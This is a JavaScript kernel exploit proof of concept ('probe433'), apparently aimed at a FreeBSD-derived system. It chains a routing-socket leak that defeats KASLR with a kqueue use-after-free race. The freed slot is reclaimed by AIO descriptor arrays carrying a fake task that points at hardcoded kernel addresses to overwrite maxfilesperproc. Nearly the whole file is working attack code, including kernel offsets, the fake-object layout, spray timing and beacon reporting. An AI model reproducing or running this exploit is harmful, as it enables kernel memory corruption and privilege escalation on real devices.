// probe433 — last content-controlled same-size reclaim: AIO count=3 array.
//
// probe430 (bind/120) did not write maxfilesperproc; static attach shows
// ta_func/ta_context are hardcoded 0x80472120/knote, so control requires a
// cross-type object that shares kqueue's zone slot. The only other persistent,
// fully user-copied 120-byte zone-128 object is the aio_submit_cmd count=3
// descriptor array (probe412 mapping):
//   desc[2]+0x00 -> +0x50 ta_pending
//   desc[2]+0x08 -> +0x58 ta_func
//   desc[2]+0x10 -> +0x60 ta_context
//
// Timing is probe372's proven shape (arm K aligned -15 -> close IMMEDIATELY ->
// spray), because probe372 reproduced 64/64 and every post-fire wait failed.
// The pipe is empty, so all three batch reads block in the aiod and the 120-byte
// descriptor array stays allocated across the drain.
//
// Canary: poll(pfds, 0x401, 0) == -1/EINVAL iff maxfilesperproc was written to 1.
//
// Rounds: 0 kqueues+pipe | 1 RTM leak | 2 calibrate + baseline |
//         3 burst+close+8 AIO submits | 4 wait+poll | 5 late poll
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, write: 4, recvfrom: 29, nanosleep: 240, poll: 209, aio_submit_cmd: 669, pipe2: 687 };
const CLOCK_MONOTONIC = 4;
const K = 400, N_AIO = 8;
const BASE_NS = 100000, CAL_NS = 200000;
const P433_SCG = 0xffffffff83b5c310n, P433_RET180 = 0xffffffff80d08650n;
const P433_THUNK0 = 0xffffffff80472868n, P433_MAXF0 = 0xffffffff83b60428n;
let ch = 0, tsArr = 0, desc = 0, out = 0, pipefd = 0, userbuf = 0;
let opt = 0, rtmts = 0, sleep100 = 0, pfds = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, rtmFd = -1, rd = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P433_SLIDE = 0x5e220000n, rtmRecv = -2;
let armA = -2, clsA = -2, calArm = -2, calCls = -2;
let aioRet = [], basePoll = -2, baseErr = -1, postPoll = -2, postErr = -1, latePoll = -2, lateErr = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildDesc() {
  for (let i = 0; i < 0x78; i++) write8(desc + i, 0);
  const thunk = P433_THUNK0 + P433_SLIDE;
  const target = P433_MAXF0 + P433_SLIDE;
  // desc0: blocking read on the empty pipe
  write64(desc + 0x00, 0n);
  write64(desc + 0x08, 1n);
  write64(desc + 0x10, BigInt(userbuf));
  write32(desc + 0x20, 0xffffffff);
  // desc1: blocking read
  write64(desc + 0x28, 0n);
  write64(desc + 0x30, 1n);
  write64(desc + 0x38, BigInt(userbuf));
  write32(desc + 0x48, 0xffffffff);
  // desc2: fake task
  write64(desc + 0x50, 1n);          // ta_pending
  write64(desc + 0x58, thunk);       // ta_func
  write64(desc + 0x60, target);      // ta_context
  write32(desc + 0x70, 0xffffffff);
}
function buildPfds() {
  for (let i = 0; i < 0x401; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  desc = malloc(0x78); out = malloc(16); userbuf = malloc(16);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16); pfds = malloc(0x401 * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildPfds();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); buildDesc();
    const c = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeA' }];
    for (let i = 0; i < N_AIO; i++) {
      c.push({ rax: SYS.aio_submit_cmd, address: t.syscall_wrapper, args: [0x1001, desc, 3, 1, out], tag: 'aio' + i });
    }
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 4) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'wait' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'postPoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'latePoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); rtmFd = num(v[3]);
    rd = -1;
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P433_SCG, s2 = b - P433_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P433_SLIDE = s1; leakOk = 1; }
      beacon('P433L', `recv=${rtmRecv}|slide=0x${P433_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P433L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]); basePoll = num(v[5]); baseErr = errnoAt(v[6]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1 - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    beacon('P433CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns|base=${basePoll}/${baseErr}`);
    return false;
  }
  if (R === 3) {
    armA = num(v[1]); clsA = num(v[2]); aioRet = [];
    for (let i = 0; i < N_AIO; i++) aioRet.push(num(v[3 + i]));
    beacon('P433H', `arm=${armA}|close=${clsA}|aio=${aioRet.join(',')}|leak=${leakOk}|slide=0x${P433_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) { postPoll = num(v[2]); postErr = errnoAt(v[3]); }
  else { latePoll = num(v[1]); lateErr = errnoAt(v[2]); }
  beacon('P433P' + R, `ret=${R === 4 ? postPoll : latePoll}|err=${R === 4 ? postErr : lateErr}`);
  return false;
}
function poc_finish() {
  beacon('P433', `leak=${leakOk}|slide=0x${P433_SLIDE.toString(16)}|a=${aNs.toFixed(1)}|arm=${armA},${clsA}|aio=${aioRet.join(',')}|base=${basePoll}/${baseErr}|post=${postPoll}/${postErr}|late=${latePoll}/${lateErr}`);
}
